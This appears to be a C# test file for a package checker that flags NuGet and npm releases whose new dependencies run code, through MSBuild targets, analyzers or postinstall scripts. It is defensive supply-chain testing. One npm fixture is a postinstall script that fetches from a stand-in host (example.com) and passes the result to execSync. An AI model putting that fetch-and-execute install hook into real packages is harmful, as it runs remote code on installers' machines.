/// <summary>
/// Whoever installs a package installs its dependencies with it, so a release that takes on a dependency that
/// runs code has started to run code.
/// </summary>
public class NewDependencyTests
{
    static readonly DateTimeOffset now = new(2026, 12, 1, 0, 0, 0, TimeSpan.Zero);

    const string task =
        """
        <Project>
          <UsingTask TaskName="Stamp" AssemblyFile="$(MSBuildThisFileDirectory)Stamp.dll" />
          <Target Name="Stamp" BeforeTargets="Build">
            <Exec Command="echo hello" />
          </Target>
        </Project>
        """;

    static string Describe(PackageMeasure measure) =>
        $"{measure.Release.Verdict}: {string.Join("; ", measure.Release.Findings.Select(_ => $"{_.Rule} {_.Message}"))}";

    static string Dependency(string id, string attributes = "", string range = "1.0.0") =>
        $"""<dependency id="{id}" version="{range}" {attributes} />""";

    static byte[] App(string version, params string[] dependencies) =>
        PackageFactory.Create(
            "Acme.App",
            version,
            $"{PackageFactory.SourceMetadata}<dependencies>{string.Concat(dependencies)}</dependencies>",
            ("lib/net8.0/Acme.App.dll", Compiler.Compile("public class App;")));

    static byte[] Library(string id, string version, params (string Path, string Content)[] files) =>
        PackageFactory.Create(
            id,
            version,
            PackageFactory.SourceMetadata,
            [
                ("lib/net8.0/Acme.dll", Compiler.Compile("public class Acme;")),
                .. files.Select(_ => (_.Path, PackageFactory.Text(_.Content)))
            ]);

    static async Task<string> Check(FakeFeed feed, IMalwareList? malware = null) =>
        Describe(await new PackageChecker(feed, null, new FixedTime(now), null, malware).Check("Acme.App", "1.0.1"));

    // Each case was tried on a real restore. What packing a project writes is exclude="Build,Analyzers".
    [Test]
    public async Task WhatReachesAProject()
    {
        const string import = """<Project><Import Project="..\build\Acme.Core.targets" /></Project>""";
        const string property = "<Project><PropertyGroup><Acme>true</Acme></PropertyGroup></Project>";
        const string packed = "exclude=\"Build,Analyzers\"";

        async Task<string> Release(string attributes, params (string Path, string Content)[] files)
        {
            var feed = new FakeFeed()
                .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
                .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Core", attributes)))
                .Add("Acme.Core", "1.0.0", now.AddDays(-900), Library("Acme.Core", "1.0.0", files));
            return await Check(feed);
        }

        await Verify(
            new
            {
                nothingThatRuns = await Release(""),
                build = await Release("", ("build/Acme.Core.targets", task)),
                buildLeftOut = await Release(packed, ("build/Acme.Core.targets", task)),
                transitive = await Release(packed, ("build/Acme.Core.targets", task), ("buildTransitive/Acme.Core.targets", property)),
                transitiveImports = await Release(packed, ("build/Acme.Core.targets", task), ("buildTransitive/Acme.Core.targets", import)),
                transitiveLeftOut = await Release("exclude=\"Build,BuildTransitive\"", ("buildTransitive/Acme.Core.targets", task)),
                onlyCompile = await Release("include=\"Compile\"", ("build/Acme.Core.targets", task), ("buildTransitive/Acme.Core.targets", task)),
                sourceFiles = await Release("", ("contentFiles/cs/any/Helper.cs", "class Helper;"))
            });
    }

    // Leaving the analyzers out makes no difference: NuGet hands them to the compiler all the same
    [Test]
    public async Task AnalyzersAlwaysReachAProject()
    {
        var core = PackageFactory.Create(
            "Acme.Core",
            "1.0.0",
            PackageFactory.SourceMetadata,
            ("lib/net8.0/Acme.Core.dll", Compiler.Compile("public class Core;")),
            ("analyzers/dotnet/cs/Acme.Core.Analyzer.dll", Compiler.Compile("public class Analyzer;", "Acme.Core.Analyzer")));
        var feed = new FakeFeed()
            .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
            .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Core", "exclude=\"Build,Analyzers\"")))
            .Add("Acme.Core", "1.0.0", now.AddDays(-900), core);

        await Verify(await Check(feed));
    }

    // NuGet gives the lowest version that will do, so what a later one does is not looked at. A dependency can be
    // asked for differently for each target framework.
    [Test]
    public async Task TheVersionsNuGetGives()
    {
        var grouped =
            $"""
             <group targetFramework="net8.0">{Dependency("Acme.Core")}</group>
             <group targetFramework="net10.0">{Dependency("Acme.Core", range: "1.5.0")}</group>
             """;
        var feed = new FakeFeed()
            .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
            .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", grouped))
            .Add("Acme.Core", "1.0.0", now.AddDays(-900), Library("Acme.Core", "1.0.0"))
            .Add("Acme.Core", "1.4.0", now.AddDays(-800), Library("Acme.Core", "1.4.0"))
            .Add("Acme.Core", "1.6.0", now.AddDays(-700), Library("Acme.Core", "1.6.0", ("build/Acme.Core.targets", task)))
            .Add("Acme.Core", "2.0.0", now.AddDays(-600), Library("Acme.Core", "2.0.0"));

        await Verify(
            new
            {
                release = await Check(feed),
                packagesOpened = feed.Opened
            });
    }

    // Nothing of a listed package is brought onto the machine, by this road either
    [Test]
    public async Task AListedDependencyIsNotRead()
    {
        async Task<object> Release(IMalwareList malware)
        {
            var feed = new FakeFeed()
                .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
                .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Core")))
                .Add("Acme.Core", "1.0.0", now.AddDays(-900), Library("Acme.Core", "1.0.0", ("build/Acme.Core.targets", task)));
            return new
            {
                release = await Check(feed, malware),
                packagesOpened = feed.Opened
            };
        }

        var listed = new FakeMalwareList().Add("MAL-2024-1", "Acme.Core", "1.0.0");
        await Verify(
            new
            {
                listed = await Release(listed),
                setAside = await Release(new MalwareExemptions(listed, ["MAL-2024-1"]))
            });
    }

    [Test]
    public async Task ADependencyThatCannotBeRead()
    {
        var feed = new FakeFeed()
            .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
            .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Core")))
            .Add("Acme.Core", "1.0.0", now.AddDays(-900), null);

        await Verify(await Check(feed));
    }

    // A property file runs nothing, so what the code beside it can do is not said. Once something starts that
    // code it is.
    [Test]
    public async Task WhatTheCodeCanDo()
    {
        const string source =
            """
            using System.Diagnostics;
            public class Stamp { public void Run() => Process.Start("git"); }
            """;

        async Task<string> Release(string targets)
        {
            var core = PackageFactory.Create(
                "Acme.Core",
                "1.0.0",
                PackageFactory.SourceMetadata,
                ("lib/net8.0/Acme.Core.dll", Compiler.Compile("public class Core;")),
                ("build/Stamp.dll", Compiler.Compile(source, "Stamp")),
                ("build/Acme.Core.targets", PackageFactory.Text(targets)));
            var feed = new FakeFeed()
                .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0"))
                .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Core")))
                .Add("Acme.Core", "1.0.0", now.AddDays(-900), core);
            return await Check(feed);
        }

        await Verify(
            new
            {
                property = await Release("<Project><PropertyGroup><Acme>true</Acme></PropertyGroup></Project>"),
                task = await Release("""<Project><UsingTask TaskName="Stamp" AssemblyFile="Stamp.dll" /></Project>""")
            });
    }

    // A package that starts to name what it had all along through something else brings nothing new
    [Test]
    public async Task ADependencyThatCameAlongAlready()
    {
        async Task<string> Release(string before)
        {
            var feed = new FakeFeed()
                .Add("Acme.App", "1.0.0", now.AddDays(-60), App("1.0.0", Dependency("Acme.Middle")))
                .Add("Acme.App", "1.0.1", now.AddDays(-30), App("1.0.1", Dependency("Acme.Middle"), Dependency("Acme.Core")))
                .Add("Acme.Core", "1.0.0", now.AddDays(-900), Library("Acme.Core", "1.0.0", ("build/Acme.Core.targets", task)))
                .Add("Acme.Middle", "1.0.0", now.AddDays(-900), Depending("Acme.Middle", "Acme.Lower"))
                // Each depends on the other, which happens
                .Add("Acme.Lower", "1.0.0", now.AddDays(-900), Depending("Acme.Lower", "Acme.Middle", before))
                .Add("Acme.Other", "1.0.0", now.AddDays(-900), Library("Acme.Other", "1.0.0"));
            return await Check(feed);
        }

        await Verify(
            new
            {
                cameAlong = await Release("Acme.Core"),
                didNot = await Release("Acme.Other")
            });
    }

    static byte[] Depending(string id, params string[] dependencies) =>
        PackageFactory.Create(
            id,
            "1.0.0",
            $"{PackageFactory.SourceMetadata}<dependencies>{string.Concat(dependencies.Select(_ => Dependency(_)))}</dependencies>",
            ("lib/net8.0/Acme.dll", Compiler.Compile("public class Acme;")));

    static NpmRelease Npm(string version, int daysAgo, string script = "") =>
        new(version, now.AddDays(-daysAgo))
        {
            PackageJson = script == "" ? "{}" : $$"""{ "scripts": { "postinstall": "{{script}}" } }""",
            Files =
            [
                ("index.js", "module.exports = 1;"),
                ("setup.js", "require('child_process').execSync(require('https').get('https://example.com'));")
            ]
        };

    static NpmRelease Widget(string version, int daysAgo, string dependencies = "{}") =>
        new(version, now.AddDays(-daysAgo))
        {
            PackageJson = $$"""{ "license": "MIT", "repository": "github:acme/widget", "dependencies": {{dependencies}} }"""
        };

    static async Task<string> CheckNpm(FakeNpm npm)
    {
        using var feed = npm.Feed();
        return Describe(await new PackageChecker(feed, null, new FixedTime(now)).Check("widget", "1.0.1"));
    }

    // npm gives the highest version that will do. What counts is the one that was out when the release was: the
    // measure of a release does not change because something else was published later.
    [Test]
    public async Task TheVersionNpmGives()
    {
        async Task<string> Release(string range, params NpmRelease[] releases) =>
            await CheckNpm(
                new FakeNpm()
                    .Add("widget", Widget("1.0.0", 60), Widget("1.0.1", 30, $$"""{ "gadget": "{{range}}" }"""))
                    .Add("gadget", releases));

        await Verify(
            new
            {
                highest = await Release("^1.0.0", Npm("1.0.0", 900), Npm("1.1.0", 800, "node setup.js")),
                notAccepted = await Release("^1.0.0", Npm("1.0.0", 900), Npm("2.0.0", 800, "node setup.js")),
                publishedLater = await Release("^1.0.0", Npm("1.0.0", 900), Npm("1.1.0", 10, "node setup.js")),
                prerelease = await Release("*", Npm("1.0.0", 900), Npm("2.0.0-beta.1", 800, "node setup.js")),
                // Made together, and the dependency published second
                onlyLater = await Release("^1.1.0", Npm("1.0.0", 900), Npm("1.1.0", 29, "node setup.js"), Npm("1.2.0", 10)),
                noneAccepted = await Release("^3.0.0", Npm("1.0.0", 900, "node setup.js"))
            });
    }

    // Put together like the release of axios in March 2026, with a dependency that was left to age first
    [Test]
    public async Task ATakeoverWithAnAgedDependency()
    {
        var npm = new FakeNpm()
            .Add(
                "widget",
                Widget("1.0.0", 60) with
                {
                    TrustedPublisher = "github",
                    Provenance = "https://github.com/acme/widget"
                },
                Widget("1.0.1", 30, """{ "plain-gadget": "^4.2.1" }"""))
            .Add("plain-gadget", Npm("4.2.0", 200), Npm("4.2.1", 100, "node setup.js"));

        await Verify(await CheckNpm(npm));
    }

    // A dependency that was there already is not looked into: it is a package of its own
    [Test]
    public async Task ADependencyThatWasThereBefore()
    {
        var npm = new FakeNpm()
            .Add("widget", Widget("1.0.0", 60, """{ "gadget": "^1.0.0" }"""), Widget("1.0.1", 30, """{ "gadget": "^2.0.0" }"""))
            .Add("gadget", Npm("1.0.0", 900), Npm("2.0.0", 800, "node setup.js"));

        await Assert.That(await CheckNpm(npm)).IsEqualTo("Pass: ");
        await Assert.That(npm.Http.Requests.Any(_ => _.Contains("gadget") && _.Contains(".tgz"))).IsFalse();
    }
}
